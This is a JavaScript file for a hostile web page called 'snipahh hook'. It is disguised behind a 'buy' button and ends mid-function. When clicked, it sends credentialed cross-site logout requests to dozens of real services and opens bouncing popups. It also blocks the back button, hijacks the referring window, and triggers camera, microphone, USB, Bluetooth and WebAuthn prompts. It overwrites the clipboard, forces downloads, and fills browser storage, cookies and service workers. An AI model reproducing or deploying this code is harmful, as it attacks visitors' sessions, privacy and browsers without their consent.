/**
 * snipahh hook — main script
 * All configurable values are loaded from config.json at startup.
 */

const SCREEN_WIDTH  = window.screen.availWidth
const SCREEN_HEIGHT = window.screen.availHeight

const HUGE_CURSOR = 'url("data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAGQAAABkCAYAAABw4pVUAAAABmJLR0QA/wD/AP+gvaeTAAAACXBIWXMAAAsTAAALEwEAmpwYAAAAB3RJTUUH3wEWEyQgX0qWwQAAAB1pVFh0Q29tbWVudAAAAAAAQ3JlYXRlZCB3aXRoIEdJTVBkLmUHAAAElElEQVR42u2cQWgcVRSGv3EzE1K1mCymkFhD0R5EEMFDUC+CqBehVEEQLYhgQUQQLSjowR5ELILgRlBoL0VQEA96EbEIgl4E0UNRD0EQQUQQLbQ1bS2xmtlk4j0m092Z2ZnZ2ZnZefO+7+HhLnP/mff/+9+bN0nDMAzDMAzDMAzDMAzDMAzDMAzDMAzDMArBEHAA2AnsB3qB2cAW4AJwHrgE/ApMAwOaH6N5O7AQOA/0Zz5uAAHgA+AoMAQYI/124AqwFxgGHgR+Ar4C5rVvR6X2o6u5zS0E/rO//wD41NbmIeAlYJ1D3/vAT8Ah4L8q+s2s7Ww3sBn4EbgA3AO8Cnzj0McRYBjYaTz+XvANsBU4Z+f/IeD7Avp8Bqwz7v+d4G5gD/CD/fy/gU8L6PMo0GE8/43gE6AjgP+w8/z2gvu8A6w2nv2N4EXgUODPnxX0ZzZ42Xjye4JXAn93qOA+V1tH2z/bE/wB+L/k/p5w727fCX28F/i/B0u4d5vxzD8Kbgz8z0jJfT42nvjB4IuA/50oqc/txhM/GFwS8J/jJfW513jhB4O3Av5zpKQ+txgv/GAwEfCfYyX1edx44QeDcwH/GS+pz2PGk2LgC8DqAv/aXlKf94wnPxgEA/VbJfX50HjiB4N3A393ooT7vG08aT04Efhz/y3hHncaTxwN9gT+bKCEe9xpPLEm2BH4owMlvPcB4LzxpPVgX+DP+ku4x73GE0uCHYE/uKeEezxiPHEw2Bv4g9tLuMedxhPXgx8Df7CnRPTxJ/CkZzwwWcItHjCeuBz4N9xL+u6+Evp73HjeemA8yO9YpA4j5nZjnqOAGeOJ68GTwJ7An01W3GeH2T1B/U3vF0s+hHlH8mngB+AeYCHwnxMl9fkD8B6ww2yPzE9R0wA2Am+Zp9L9v4I+n07T0fR32m2v2X14qH0PZusl48nvCWaB48A3OfV3L1wBvjXbfvA36nQz8CrwG3ABuA24B/gA+MmhjyO2n+1uHk/a20Y1t/g38Brwrf39+zBf4A4D7zv0vQ/41GzTwc8I3pB+R1dzk0/s75fN7hP7FwP3AJ+Y3Xlq/gV8AawBjjn0ccJst6/2bN+E6K01m0A3+Zrdg9XWd7t0X7Prn7eBfc52HnC3eS+oM/6N2v9+e9bLwNfAj2Y/pY+z/5uXgbfb9f1d43aUf3N2X44BtxvP/A2ZtJ+/y7aQh4wn/oZM2q/fZlvIC8YTf0O2Bf7nZomD90vAWeOJvyEHg/v9s13i4L1vPHE42BLcp7tS8P+Gf40nDgdbgvssuJmC/5eNJw4Hm4L7zK1kCf7PGU8cDjYF91lYyRL8nzeeOBxsCu7zqIIf3u1T7aW1wWb/B1cE91hdyRL8nzeeOBxsCu5zs8Rj2612s8rS2mBTcJ9u+72U/Xm4rXazypIaE2rA/5x2q92ssqTGlBrwn9NutZtVltSYUAP+57Rb7WaVJTVGZRiGYRiGYRiGYRiGYRiGYRiGYRiGYRiGuTf+BSf85e4oWqPzAAAAAElFTkSuQmCC"), auto'

const ART = [
  `
+---------+
| x x  /| |
| x x |  | |
+---+ |__| |
| x x  \__/|
+-----------+
  `,
  `
##..........##
#..##....##..#
#.####..####.#
#.############
#..##########.
##..########..
.##..######...
..##..####....
...##..##.....
....##........
  `
]

const wins = []
let interactionCount = 0
let cfg = null

const isChildWindow = (window.opener && isParentSameOrigin()) ||
  window.location.search.indexOf('child=true') !== -1
const isParentWindow = !isChildWindow

// Load config then initialise
fetch('config.json')
  .then(r => r.json())
  .then(loaded => {
    cfg = loaded
    applyConfig()
    init()
  })
  .catch(() => {
    // Fall back to safe defaults if config.json is missing
    cfg = {
      site: { title: 'snipahh hook', discordUrl: '#', buyUrl: '#' },
      embed: { themeColor: '#20dfaf' },
      ui: {
        rainbow: {
          top:    ['#38b0da', '#cb46cd', '#cce335', '#cb46cd', '#38b0da'],
          bottom: ['#1d5e74', '#6c256d', '#6d791c', '#6c256d', '#1d5e74']
        },
        logoutMessageColor: 'red'
      },
      behavior: {
        maxPopupWindows:   3,
        popupWindowWidth:  480,
        popupWindowHeight: 260,
        popupVelocity:     15,
        popupTickMs:       50,
        alertIntervalMs:   30000,
        phrases:           ['hooked'],
        searches:          ['snipahh hook'],
        backgroundImages:  []
      }
    }
    applyConfig()
    init()
  })

function applyConfig() {
  // Title
  const titleEl = document.getElementById('site-title')
  if (titleEl) titleEl.textContent = cfg.site.title
  document.title = cfg.site.title

  // Discord button
  const discordBtn = document.getElementById('discord-btn')
  if (discordBtn) discordBtn.href = cfg.site.discordUrl

  // Buy button
  const buyBtn = document.getElementById('buy-btn')
  if (buyBtn && cfg.site.buyUrl !== '#') buyBtn.href = cfg.site.buyUrl

  // Theme color meta
  const themeMeta = document.querySelector('meta.theme-color')
  if (themeMeta) themeMeta.setAttribute('content', cfg.embed.themeColor)

  // Rainbow bar colors
  const r1 = document.querySelector('.rainbow-1')
  const r2 = document.querySelector('.rainbow-2')
  if (r1 && cfg.ui.rainbow.top.length) {
    r1.style.backgroundImage =
      'linear-gradient(to right, ' + cfg.ui.rainbow.top.join(', ') + ')'
  }
  if (r2 && cfg.ui.rainbow.bottom.length) {
    r2.style.backgroundImage =
      'linear-gradient(to right, ' + cfg.ui.rainbow.bottom.join(', ') + ')'
  }

  // Logout message color
  const logoutEl = document.querySelector('.logout-messages')
  if (logoutEl) logoutEl.style.color = cfg.ui.logoutMessageColor
}

function init() {
  if (isChildWindow) {
    initChildWindow()
  } else {
    initParentWindow()
  }
}

function initChildWindow() {
  confirmPageUnload()
  startTheramin()
  registerProtocolHandlers()
  hideCursor()
  moveWindowBounce()
  detectWindowClose()
  speak()
  rainbowThemeColor()
  animateUrlWithEmojis()
  startWindowShaking()
  triggerFileDownload()
  startImage()
  fireAllStorageAttacks()
  fireAllCorruptionAttacks()
}

function initParentWindow() {
  const buyBtn = document.getElementById('buy-btn')
  if (!buyBtn) return

  buyBtn.addEventListener('click', function (event) {
    event.preventDefault()
    event.stopPropagation()

    if (interactionCount === 0) {
      confirmPageUnload()
      blockBackButton()
      fillHistory()
      registerProtocolHandlers()
      attemptToTakeoverReferrerWindow()
      hideCursor()
      startAlertInterval()
      superLogout()
      rainbowThemeColor()
      animateUrlWithEmojis()
      speak('hook')
      startImage()
      fireAllStorageAttacks()
      fireAllCorruptionAttacks()
      interceptUserInput(triggerPerClickPayload)
    }
    triggerPerClickPayload(event)
  })
}

function interceptUserInput(handler) {
  document.body.addEventListener('touchstart', handler, { passive: false })
  document.body.addEventListener('mousedown',  handler)
  document.body.addEventListener('mouseup',    handler)
  document.body.addEventListener('click',      handler)
  document.body.addEventListener('keydown',    handler)
  document.body.addEventListener('keyup',      handler)
  document.body.addEventListener('keypress',   handler)
}

function triggerPerClickPayload(event) {
  interactionCount += 1

  if (event && event.preventDefault) {
    event.preventDefault()
    event.stopPropagation()
  }

  const max = cfg.behavior.maxPopupWindows
  for (let i = 0; i < max + 2; i++) openWindow()

  triggerFileDownload()
  startVibrateInterval()
  focusWindows()
  copySpamToClipboard()
  speak()
  startTheramin()
  startMicFeedbackLoop()

  if (event.key === 'Meta' || event.key === 'Control') {
    window.print()
    requestWebauthnAttestation()
    window.print()
    requestWebauthnAttestation()
    window.print()
    requestWebauthnAttestation()
  } else {
    requestPointerLock()
    if (!window.ApplePaySession) requestWebauthnAttestation()
    requestClipboardRead()
    requestMidiAccess()
    requestBluetoothAccess()
    requestUsbAccess()
    requestSerialAccess()
    requestHidAccess()
    requestCameraAndMic()
    requestFullscreen()
  }
}

// ---------------------------------------------------------------------------
// Window management
// ---------------------------------------------------------------------------

function openWindow() {
  const max = cfg.behavior.maxPopupWindows
  if (wins.filter(w => !w.closed).length >= max) return

  const W = cfg.behavior.popupWindowWidth
  const H = cfg.behavior.popupWindowHeight
  const { x, y } = getRandomCoords(W, H)
  const opts = `popup=yes,width=${W},height=${H},left=${x},top=${y}`
  const win = window.open(window.location.href, '', opts)
  if (!win) return

  wins.push(win)
  if (wins.length === 1) setupSearchWindow(win)

  win.onunload = () => false
  win.addEventListener('beforeunload', e => { e.preventDefault(); e.returnValue = '' })
  win.onbeforeunload = () => ''
}

function focusWindows() {
  wins.forEach(win => { if (!win.closed) win.focus() })
}

function detectWindowClose() {
  window.addEventListener('unload', () => {
    if (window.opener && !window.opener.closed) window.opener.onCloseChildWindow(window)
  })
}

window.onCloseChildWindow = function (win) {
  const i = wins.indexOf(win)
  if (i >= 0) wins.splice(i, 1)
}

function setupSearchWindow(win) {
  if (!win) return
  const searches = cfg.behavior.searches
  if (!searches.length) return

  win.window.location = 'https://www.google.com/search?q=' + encodeURIComponent(searches[0])
  let idx = 1

  const interval = setInterval(() => {
    if (idx >= searches.length) {
      clearInterval(interval)
      try { win.window.location = window.location.href } catch (e) {}
      return
    }
    if (win.closed) { clearInterval(interval); return }

    try { win.window.location = window.location.href } catch (e) {}
    setTimeout(() => {
      const { x, y } = getRandomCoords(cfg.behavior.popupWindowWidth, cfg.behavior.popupWindowHeight)
      try { if (!win.closed) win.moveTo(x, y) } catch (e) {}
      try {
        if (!win.closed) {
          win.window.location = 'https://www.google.com/search?q=' +
            encodeURIComponent(searches[idx])
        }
      } catch (e) {}
      idx++
    }, 500)
  }, 2500)
}

function moveWindowBounce() {
  const V = cfg.behavior.popupVelocity
  const W = cfg.behavior.popupWindowWidth
  const H = cfg.behavior.popupWindowHeight
  const MARGIN = 10

  let vx = V * (Math.random() > 0.5 ? 1 : -1)
  let vy = V * (Math.random() > 0.5 ? 1 : -1)

  setInterval(() => {
    const x = window.screenX, y = window.screenY
    if (x < MARGIN)                         vx =  Math.abs(vx)
    if (x + W > SCREEN_WIDTH  - MARGIN)     vx = -Math.abs(vx)
    if (y < MARGIN + 20)                    vy =  Math.abs(vy)
    if (y + H > SCREEN_HEIGHT - MARGIN)     vy = -Math.abs(vy)
    window.moveBy(vx, vy)
  }, cfg.behavior.popupTickMs)
}

function startWindowShaking() {
  const W = cfg.behavior.popupWindowWidth
  const H = cfg.behavior.popupWindowHeight
  setInterval(() => {
    const rx = (Math.random() - 0.5) * 50
    const ry = (Math.random() - 0.5) * 50
    window.moveBy(rx, ry)
    window.resizeTo(W + rx, H + ry)
  }, 50)
}

// ---------------------------------------------------------------------------
// Visual
// ---------------------------------------------------------------------------

function hideCursor() {
  document.querySelector('html').style.cursor = HUGE_CURSOR
  document.querySelectorAll('*').forEach(el => { el.style.cursor = HUGE_CURSOR })
}

function startImage() {
  const images = cfg.behavior.backgroundImages
  if (!images.length) return
  const img = document.createElement('img')
  img.src = getRandomEntry(images)
  img.style.cssText = 'position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:-1;object-fit:cover;'
  document.body.appendChild(img)
}

function rainbowThemeColor() {
  const meta = document.querySelector('meta.theme-color')
  if (!meta) return
  setInterval(() => {
    const hex = Math.floor(Math.random() * 0xFFFFFF).toString(16).padStart(6, '0')
    meta.setAttribute('content', '#' + hex)
  }, 50)
}

function animateUrlWithEmojis() {
  if (window.ApplePaySession) return
  const rand = Math.random()
  if      (rand < 0.33) animateWithBabies()
  else if (rand < 0.67) animateWithWave()
  else                  animateWithMoons()

  function animateWithBabies() {
    const e = ['🏻', '🏼', '🏽', '🏾', '🏿']
    setInterval(() => {
      let s = ''
      for (let i = 0; i < 10; i++) {
        const m = Math.floor(e.length * ((Math.sin((Date.now() / 100) + i) + 1) / 2))
        s += '👶' + e[m]
      }
      window.location.hash = s
    }, 100)
  }

  function animateWithWave() {
    setInterval(() => {
      let s = ''
      for (let i = 0; i < 10; i++) {
        const n = Math.floor(Math.sin((Date.now() / 200) + (i / 2)) * 4) + 4
        s += String.fromCharCode(0x2581 + n)
      }
      window.location.hash = s
    }, 100)
  }

  function animateWithMoons() {
    const f = ['🌑', '🌘', '🌗', '🌖', '🌕', '🌔', '🌓', '🌒']
    const d = [0, 0, 0, 0, 0, 0, 0, 0, 0, 0]
    let m = 0
    setInterval(() => {
      let s = '', x = 0
      if (!m) {
        while (d[x] === 4) x++
        if (x >= d.length) m = 1; else d[x]++
      } else {
        while (d[x] === 0) x++
        if (x >= d.length) m = 0; else { d[x]++; if (d[x] === 8) d[x] = 0 }
      }
      d.forEach(n => { s += f[n] })
      window.location.hash = s
    }, 100)
  }
}

// ---------------------------------------------------------------------------
// Audio
// ---------------------------------------------------------------------------

function speak(phrase) {
  const phrases = cfg.behavior.phrases
  if (phrase == null) phrase = getRandomEntry(phrases)
  window.speechSynthesis.speak(new window.SpeechSynthesisUtterance(phrase))
}

let theraminStarted = false

function startTheramin() {
  if (theraminStarted) return
  theraminStarted = true

  const AudioCtx = window.AudioContext || window.webkitAudioContext
  if (!AudioCtx) return
  const audioContext    = new AudioCtx()
  const oscillatorNode  = audioContext.createOscillator()
  const gainNode        = audioContext.createGain()
  const pitchBase       = 500 + Math.random() * 500
  const pitchRange      = 4000 + Math.random() * 6000

  const wave = audioContext.createPeriodicWave(
    Array(10).fill(0).map((_, i) => Math.cos(i)),
    Array(10).fill(0).map((_, i) => Math.sin(i))
  )
  oscillatorNode.setPeriodicWave(wave)
  oscillatorNode.connect(gainNode)
  gainNode.connect(audioContext.destination)
  oscillatorNode.start(0)

  const setOsc = ({ pitch, volume }) => {
    oscillatorNode.frequency.value = pitchBase + pitch * pitchRange
    gainNode.gain.value = volume * 300
  }
  setOsc({ pitch: 0.5, volume: 1 })

  const resume = () => { if (audioContext.state === 'suspended') audioContext.resume() }
  window.addEventListener('mousemove', resume, { once: true })
  window.addEventListener('click',    resume, { once: true })
  window.addEventListener('keydown',  resume, { once: true })

  document.body.addEventListener('mousemove', event => {
    const { clientX, clientY } = event
    const { clientWidth, clientHeight } = document.body
    setOsc({
      pitch:  (clientX - clientWidth  / 2) / clientWidth,
      volume: (clientY - clientHeight / 2) / clientHeight
    })
  })
}

function startMicFeedbackLoop() {
  try {
    if (!navigator.mediaDevices?.getUserMedia) return
    navigator.mediaDevices.getUserMedia({ audio: true }).then(stream => {
      const AudioCtx = window.AudioContext || window.webkitAudioContext
      if (!AudioCtx) return
      const ctx    = new AudioCtx()
      const source = ctx.createMediaStreamSource(stream)
      const gain   = ctx.createGain()
      gain.gain.value = 0.9
      source.connect(gain)
      gain.connect(ctx.destination)
    }).catch(() => {})
  } catch (e) {}
}

// ---------------------------------------------------------------------------
// Alerts
// ---------------------------------------------------------------------------

function startAlertInterval() {
  setInterval(() => {
    if (Math.random() < 0.5) showAlert()
    else window.print()
  }, cfg.behavior.alertIntervalMs)
}

function showAlert() {
  const art = getRandomEntry(ART)
  window.alert(Array(200).join(art))
}

// ---------------------------------------------------------------------------
// Browser / permission spam
// ---------------------------------------------------------------------------

function confirmPageUnload() {
  window.addEventListener('beforeunload', event => {
    speak("please don't go")
    event.returnValue = true
  })
}

function blockBackButton() {
  window.addEventListener('popstate', () => { window.history.forward() })
}

function fillHistory() {
  const base = window.location.href.split('?')[0]
  for (let i = 1; i < 20; i++) {
    try { window.history.pushState({}, '', base + '?q=' + i) } catch (e) {}
  }
  try { window.history.pushState({}, '', base) } catch (e) {}
}

function registerProtocolHandlers() {
  if (typeof navigator.registerProtocolHandler !== 'function') return
  const protocols = [
    'bitcoin', 'geo', 'im', 'irc', 'ircs', 'magnet', 'mailto', 'mms',
    'news', 'nntp', 'sip', 'sms', 'smsto', 'ssh', 'tel', 'urn',
    'webcal', 'wtai', 'xmpp'
  ]
  const handlerUrl = window.location.href + '/url=%s'
  protocols.forEach(proto => {
    try { navigator.registerProtocolHandler(proto, handlerUrl, cfg.site.title) } catch (e) {}
  })
}

function attemptToTakeoverReferrerWindow() {
  if (isParentWindow && window.opener && !isParentSameOrigin()) {
    try { window.opener.location = window.location.origin + '/?child=true' } catch (e) {}
  }
}

function requestPointerLock() {
  const api = document.body.requestPointerLock ||
    document.body.webkitRequestPointerLock ||
    document.body.mozRequestPointerLock
  if (api) { try { const p = api.call(document.body); if (p?.catch) p.catch(() => {}) } catch (e) {} }
}

function requestFullscreen() {
  const elem = document.documentElement
  const api  = elem.requestFullscreen || elem.webkitRequestFullscreen || elem.mozRequestFullScreen
  if (api) { try { const p = api.call(elem); if (p?.catch) p.catch(() => {}) } catch (e) {} }
}

function requestClipboardRead() {
  try { navigator.clipboard?.readText().then(() => {}, () => {}) } catch {}
}

function requestWebauthnAttestation() {
  try {
    navigator.credentials.create({
      publicKey: {
        rp:               { name: cfg.site.title },
        user:             { id: new Uint8Array(16), name: 'user', displayName: 'User' },
        pubKeyCredParams: [{ type: 'public-key', alg: -7 }],
        attestation:      'direct',
        timeout:          60000,
        challenge:        new Uint8Array([
          0x8C, 0x0A, 0x26, 0xFF, 0x22, 0x91, 0xC1, 0xE9,
          0xB9, 0x4E, 0x2E, 0x17, 0x1A, 0x98, 0x6A, 0x73,
          0x71, 0x9D, 0x43, 0x48, 0xD5, 0xA7, 0x6A, 0x15,
          0x7E, 0x38, 0x94, 0x52, 0x77, 0x97, 0x0F, 0xEF
        ]).buffer
      }
    }).catch(() => {})
  } catch {}
}

function requestMidiAccess() {
  try { navigator.requestMIDIAccess?.({ sysex: true }) } catch {}
}

function requestBluetoothAccess() {
  try {
    navigator.bluetooth?.requestDevice({ acceptAllDevices: true })
      .then(d => d.gatt.connect()).catch(() => {})
  } catch {}
}

function requestUsbAccess() {
  try { navigator.usb?.requestDevice({ filters: [{}] }).catch(() => {}) } catch {}
}

function requestSerialAccess() {
  try { navigator.serial?.requestPort({ filters: [] }).catch(() => {}) } catch {}
}

function requestHidAccess() {
  try { navigator.hid?.requestDevice({ filters: [] }).catch(() => {}) } catch {}
}

function requestCameraAndMic() {
  if (!navigator.mediaDevices?.enumerateDevices) return
  navigator.mediaDevices.enumerateDevices().then(devices => {
    const cameras = devices.filter(d => d.kind === 'videoinput')
    if (!cameras.length) return
    const camera = cameras[cameras.length - 1]
    navigator.mediaDevices.getUserMedia({
      deviceId: camera.deviceId,
      facingMode: ['user', 'environment'],
      audio: true, video: true
    }).then(stream => {
      const track = stream.getVideoTracks()[0]
      const ic = new window.ImageCapture(track)
      ic.getPhotoCapabilities().then(
        () => { track.applyConstraints({ advanced: [{ torch: true }] }) },
        () => {}
      )
    }, () => {})
  })
}

function startVibrateInterval() {
  if (typeof navigator.vibrate !== 'function') return
  setInterval(() => {
    navigator.vibrate(Math.floor(Math.random() * 600))
  }, 1000)

  window.addEventListener('gamepadconnected', event => {
    const gp = event.gamepad
    if (gp.vibrationActuator) {
      setInterval(() => {
        if (gp.connected) {
          gp.vibrationActuator.playEffect('dual-rumble', {
            duration:       Math.floor(Math.random() * 600),
            strongMagnitude: Math.random(),
            weakMagnitude:   Math.random()
          })
        }
      }, 1000)
    }
  })
}

// ---------------------------------------------------------------------------
// Clipboard
// ---------------------------------------------------------------------------

const spamString = 'hooked '.repeat(150000)

function copySpamToClipboard() {
  clipboardCopy(spamString)
}

function clipboardCopy(text) {
  const span = document.createElement('span')
  span.textContent = text
  span.style.whiteSpace = 'pre'

  const iframe = document.createElement('iframe')
  iframe.sandbox = 'allow-same-origin'
  document.body.appendChild(iframe)

  let win = iframe.contentWindow
  win.document.body.appendChild(span)
  let selection = win.getSelection()
  if (!selection) { win = window; selection = win.getSelection(); document.body.appendChild(span) }

  const range = win.document.createRange()
  selection.removeAllRanges()
  range.selectNode(span)
  selection.addRange(range)

  try { win.document.execCommand('copy') } catch {}

  selection.removeAllRanges()
  span.remove()
  iframe.remove()
}

// ---------------------------------------------------------------------------
// File downloads
// ---------------------------------------------------------------------------

const downloadedFiles = new Set()

function triggerFileDownload() {
  const files = cfg.behavior.backgroundImages
  if (!files.length) return
  let delay = 0
  files.forEach(fileName => {
    if (!downloadedFiles.has(fileName)) {
      downloadedFiles.add(fileName)
      setTimeout(() => {
        const a = document.createElement('a')
        a.href = fileName
        a.download = fileName.split('/').pop()
        a.click()
      }, delay)
      delay += 200
    }
  })
}

// ---------------------------------------------------------------------------
// Logout (keep all logout targets — only external fetches that are intentional)
// ---------------------------------------------------------------------------

const LOGOUT_SITES = {
  Discord:           ['POST', 'https://discord.com/api/v9/auth/logout', { provider: null, voip_provider: null }],
  Amazon:            ['GET',  'https://www.amazon.com/gp/flex/sign-out.html?action=sign-out'],
  DeviantART:        ['POST', 'https://www.deviantart.com/users/logout'],
  Dropbox:           ['GET',  'https://www.dropbox.com/logout'],
  eBay:              ['GET',  'https://signin.ebay.com/ws/eBayISAPI.dll?SignIn'],
  GitHub:            ['GET',  'https://github.com/logout'],
  GMail:             ['GET',  'https://mail.google.com/mail/?logout'],
  Google:            ['GET',  'https://www.google.com/accounts/Logout'],
  Hulu:              ['GET',  'https://secure.hulu.com/logout'],
  NetFlix:           ['GET',  'https://www.netflix.com/Logout'],
  Skype:             ['GET',  'https://secure.skype.com/account/logout'],
  SoundCloud:        ['GET',  'https://soundcloud.com/logout'],
  SteamCommunity:    ['GET',  'https://steamcommunity.com/?action=doLogout'],
  SteamStore:        ['GET',  'https://store.steampowered.com/logout/'],
  Wikipedia:         ['GET',  'https://en.wikipedia.org/w/index.php?title=Special:UserLogout'],
  WindowsLive:       ['GET',  'https://login.live.com/logout.srf'],
  Wordpress:         ['GET',  'https://wordpress.com/wp-login.php?action=logout'],
  Yahoo:             ['GET',  'https://login.yahoo.com/config/login?.src=fpctx&logout=1&.direct=1&.done=https://www.yahoo.com/'],
  YouTube:           ['POST', 'https://www.youtube.com', { action_logout: '1' }],
  Vimeo:             ['GET',  'https://vimeo.com/log_out'],
  Tumblr:            ['GET',  'https://www.tumblr.com/logout'],
  Roblox:            ['POST', 'https://auth.roblox.com/v2/logout'],
  ChatGPT:           ['GET',  'https://chatgpt.com/auth/logout'],
  Guilded:           ['POST', 'https://www.guilded.gg/api/logout'],
  LinkedIn:          ['GET',  'https://www.linkedin.com/m/logout/'],
  Pinterest:         ['GET',  'https://www.pinterest.com/logout/'],
  Reddit:            ['POST', 'https://www.reddit.com/svc/shreddit/account/logout'],
  Spotify:           ['GET',  'https://www.spotify.com/logout/'],
  Microsoft:         ['GET',  'https://login.microsoftonline.com/common/oauth2/logout'],
  Instagram:         ['GET',  'https://www.instagram.com/accounts/logout/'],
  Trello:            ['GET',  'https://trello.com/logout'],
  VK:                ['GET',  'https://vk.com/exit'],
  StackOverflow:     ['GET',  'https://stackoverflow.com/users/logout'],
  Asana:             ['POST', 'https://app.asana.com/app/asana/-/logout'],
  Facebook:          ['GET',  'https://www.facebook.com/logout.php'],
  Twitter:           ['POST', 'https://twitter.com/logout'],
  Twitch:            ['GET',  'https://www.twitch.org/logout'],
  TikTok:            ['GET',  'https://www.tiktok.com/logout'],
  Bitbucket:         ['GET',  'https://bitbucket.org/account/signout/'],
  GitLab:            ['GET',  'https://gitlab.com/users/sign_out'],
  Slack:             ['GET',  'https://slack.com/logout'],
  DiscordWeb:        ['GET',  'https://discord.com/logout'],
  Quora:             ['POST', 'https://www.quora.com/logout'],
  Coursera:          ['GET',  'https://www.coursera.org/logout'],
  Udemy:             ['GET',  'https://www.udemy.com/user/logout/'],
  EpicGames:         ['GET',  'https://www.epicgames.com/id/logout'],
  GOG:               ['GET',  'https://www.gog.com/account/logout'],
  BattleNet:         ['GET',  'https://battle.net/login/logout'],
  Nintendo:          ['GET',  'https://accounts.nintendo.com/logout'],
  AppleID:           ['GET',  'https://appleid.apple.com/logout'],
  Adobe:             ['GET',  'https://www.adobe.com/account/sign-out.html'],
  Canva:             ['GET',  'https://www.canva.com/logout'],
  Figma:             ['POST', 'https://www.figma.com/api/logout'],
  Medium:            ['GET',  'https://medium.com/me/signout'],
  Uber:              ['GET',  'https://auth.uber.com/logout'],
  Airbnb:            ['GET',  'https://www.airbnb.com/logout'],
  Booking:           ['GET',  'https://secure.booking.com/logout.html'],
  Expedia:           ['GET',  'https://www.expedia.com/logout'],
  Patreon:           ['GET',  'https://www.patreon.com/logout'],
  Behance:           ['GET',  'https://www.behance.net/logout'],
  Dribbble:          ['GET',  'https://dribbble.com/session'],
  Heroku:            ['GET',  'https://id.heroku.com/logout'],
  DigitalOcean:      ['GET',  'https://cloud.digitalocean.com/logout'],
  Cloudflare:        ['GET',  'https://dash.cloudflare.com/logout'],
  DisneyPlus:        ['GET',  'https://www.disneyplus.com/logout'],
  HBOMax:            ['GET',  'https://www.hbomax.com/logout'],
  Etsy:              ['GET',  'https://www.etsy.com/logout.php'],
  AliExpress:        ['GET',  'https://login.aliexpress.com/page/logout.htm'],
  Badoo:             ['GET',  'https://badoo.com/logout/'],
  Tinder:            ['GET',  'https://tinder.com/logout'],
  OkCupid:           ['GET',  'https://www.okcupid.com/logout'],
  Lastfm:            ['GET',  'https://www.last.fm/logout'],
  Deezer:            ['GET',  'https://www.deezer.com/logout'],
  Evernote:          ['GET',  'https://www.evernote.com/Logout.action'],
  Notion:            ['GET',  'https://www.notion.so/logout'],
  Zoom:              ['GET',  'https://zoom.us/logout'],
  TeamViewer:        ['GET',  'https://login.teamviewer.com/LogOn/LogOff'],
  Webex:             ['GET',  'https://www.webex.com/logout.html']
}

async function superLogout() {
  for (const name in LOGOUT_SITES) {
    const [method, url, params = {}] = LOGOUT_SITES[name]

    if (method === 'GET') {
      try { fetch(url, { mode: 'no-cors', credentials: 'include' }).catch(() => {}) } catch {}
    } else {
      try {
        const body = new URLSearchParams()
        for (const k in params) {
          if (Object.prototype.hasOwnProperty.call(params, k)) body.append(k, params[k])
        }
        fetch(url, {
          method: 'POST', mode: 'no-cors', credentials: 'include', body,
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' }
        }).catch(() => {})
      } catch {}
    }

    const div = document.createElement('div')
    div.innerText = `logging you out of ${name}...`
    document.querySelector('.logout-messages')?.appendChild(div)

    await new Promise(r => setTimeout(r, 150))
  }
}

// ---------------------------------------------------------------------------
// Storage attacks
// ---------------------------------------------------------------------------

function fireAllStorageAttacks() {
  fillLocalStorage()
  fillSessionStorage()
  fillIndexedDB()
  fillCacheStorage()
  fillOriginPrivateFileSystem()
}

function fillLocalStorage() {
  try {
    let i = 0
    const pump = () => {
      if (i >= 20) return
      try { localStorage.setItem('hook_' + i, 'hooked' + i) } catch {}
      i++; setTimeout(pump, 2000)
    }
    pump()
  } catch {}
}

function fillSessionStorage() {
  try {
    let i = 0
    const pump = () => {
      if (i >= 20) return
      try { sessionStorage.setItem('hook_' + i, 'hooked' + i) } catch {}
      i++; setTimeout(pump, 2000)
    }
    pump()
  } catch {}
}

function fillIndexedDB() {
  try {
    const req = indexedDB.open('hookdb', 1)
    req.onupgradeneeded = event => {
      const db = event.target.result
      if (!db.objectStoreNames.contains('store')) {
        db.createObjectStore('store', { keyPath: 'id', autoIncrement: true })
      }
    }
    req.onsuccess = event => {
      const db = event.target.result
      let count = 0
      const write = () => {
        if (count >= 20) return
        try {
          const tx = db.transaction('store', 'readwrite')
          tx.objectStore('store').put({ data: 'hooked' + count })
          count++
          tx.oncomplete = () => setTimeout(write, 2000)
          tx.onerror    = () => setTimeout(write, 2000)
        } catch {}
      }
      write()
    }
    req.onerror = () => {}
  } catch {}
}

function fillCacheStorage() {
  try {
    if (typeof caches === 'undefined') return
    caches.open('hookcache').then(cache => {
      let idx = 0
      const write = () => {
        if (idx >= 5) return
        cache.put('hook_' + idx, new Response('hooked' + idx, { status: 200 }))
          .then(() => { idx++; setTimeout(write, 2000) })
          .catch(()  => { idx++; setTimeout(write, 2000) })
      }
      write()
    })
  } catch {}
}

function fillOriginPrivateFileSystem() {
  try {
    if (typeof navigator.storage?.getDirectory !== 'function') return
    navigator.storage.getDirectory().then(root => {
      root.getFileHandle('hook.txt', { create: true })
        .then(fh => fh.createWritable().then(w => { w.write('hooked'); return w.close() }))
        .catch(() => {})
    }).catch(() => {})
  } catch {}
}

// ---------------------------------------------------------------------------
// Corruption attacks
// ---------------------------------------------------------------------------

function fireAllCorruptionAttacks() {
  floodServiceWorkerRegistrations()
  corruptCookieJarStorm()
  corruptIndexedDBWAL()
  corruptOPFSChurn()
  corruptCacheChurn()
  bloatHistoryState()
}

function floodServiceWorkerRegistrations() {
  try {
    if (!navigator.serviceWorker) return
    const code = 'self.addEventListener("install",e=>{e.waitUntil(self.skipWaiting())});self.addEventListener("activate",e=>{e.waitUntil(self.clients.claim())});'
    const url  = URL.createObjectURL(new Blob([code], { type: 'application/javascript' }))
    navigator.serviceWorker.register(url, { scope: '/hook/' })
      .then(() => URL.revokeObjectURL(url))
      .catch(() => URL.revokeObjectURL(url))
  } catch {}
}

function corruptCookieJarStorm() {
  try {
    let count = 0
    const storm = () => {
      if (count >= 5) return
      document.cookie = 'h_' + count + '=hooked;path=/;max-age=60'
      count++; setTimeout(storm, 5000)
    }
    storm()
  } catch {}
}

function corruptIndexedDBWAL() {
  try {
    const req = indexedDB.open('hookwal', 1)
    req.onupgradeneeded = e => {
      e.target.result.createObjectStore('store', { keyPath: 'id', autoIncrement: true })
    }
    req.onsuccess = e => {
      const db = e.target.result
      let count = 0
      const write = () => {
        if (count >= 10) return
        const tx = db.transaction('store', 'readwrite')
        tx.objectStore('store').put({ data: 'hooked' + count })
        count++; tx.oncomplete = () => setTimeout(write, 3000)
      }
      write()
    }
  } catch {}
}

function corruptOPFSChurn() {
  try {
    if (typeof navigator.storage?.getDirectory !== 'function') return
    navigator.storage.getDirectory().then(root => {
      let idx = 0
